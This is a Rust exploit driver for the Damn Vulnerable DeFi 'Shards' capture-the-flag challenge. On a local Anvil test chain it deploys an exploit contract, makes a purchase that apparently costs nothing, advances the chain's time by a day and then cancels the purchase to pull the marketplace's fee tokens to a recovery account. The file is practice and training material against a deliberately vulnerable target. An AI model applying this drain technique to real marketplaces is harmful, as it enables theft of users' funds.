//! Damn Vulnerable DeFi — Shards.
//!
//! Recover the marketplace's fee tokens to the recovery account.

use alloy::providers::Provider as _;
use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::shards::*;

alloy::sol!(
    #[sol(rpc)]
    ShardsExploit,
    "out/DvdShards.sol/ShardsExploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let setup = crate::clanker::roles()?;
        let exploit = ShardsExploit::deploy(setup.provider().clone()).await?;

        // The purchase costs nothing; the practice account keeps its one
        // transaction for the cancellation.
        exploit
            .fill(target.address, 1, alloy::primitives::U256::from(10u8))
            .from(setup.some_user.address())
            .send()
            .await?
            .watch()
            .await?;

        // A purchase can be cancelled only from the next day on.
        provider
            .raw_request::<_, i64>("anvil_increaseTime".into(), (86_400i64,))
            .await?;
        provider.raw_request::<_, ()>("anvil_mine".into(), (1u64,)).await?;

        exploit
            .finish(target.address, 1, target.recovery)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
